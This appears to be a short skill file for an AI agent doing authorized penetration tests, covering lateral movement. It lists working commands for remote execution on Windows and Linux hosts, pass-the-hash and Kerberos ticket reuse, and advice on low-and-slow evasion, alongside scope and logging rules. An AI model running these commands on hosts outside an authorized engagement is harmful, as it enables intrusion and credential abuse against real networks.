---
name: lateral-movement
description: Use when moving between authorized hosts using valid credentials, hashes, tickets, or remote execution.
---

# Lateral Movement (4th Platoon — BlackOps Unit)

## Windows
```bash
nxc smb <target> -u user -p pass -x whoami
nxc winrm <target> -u user -p pass -x whoami
impacket-psexec DOMAIN/user:pass@<target>
impacket-wmiexec DOMAIN/user:pass@<target>
evil-winrm -i <target> -u user -p pass
```

## Linux
```bash
ssh user@<target>
ssh -i key user@<target>
ansible -i hosts all -m shell -a id
```

## Credential material
- NTLM hash: `-H <hash>` (pass-the-hash).
- Kerberos ticket: `export KRB5CCNAME=...; impacket-* -k -no-pass`.
- SSH keys, cloud roles, CI tokens.

## Rules
- Move only to in-scope hosts.
- Avoid noisy execution when low-and-slow is required.
- Do not create domain-wide changes.
- Record each hop, credential used (redacted), and cleanup.

## Output
Path graph, access level per host, evidence, and detection exposure.
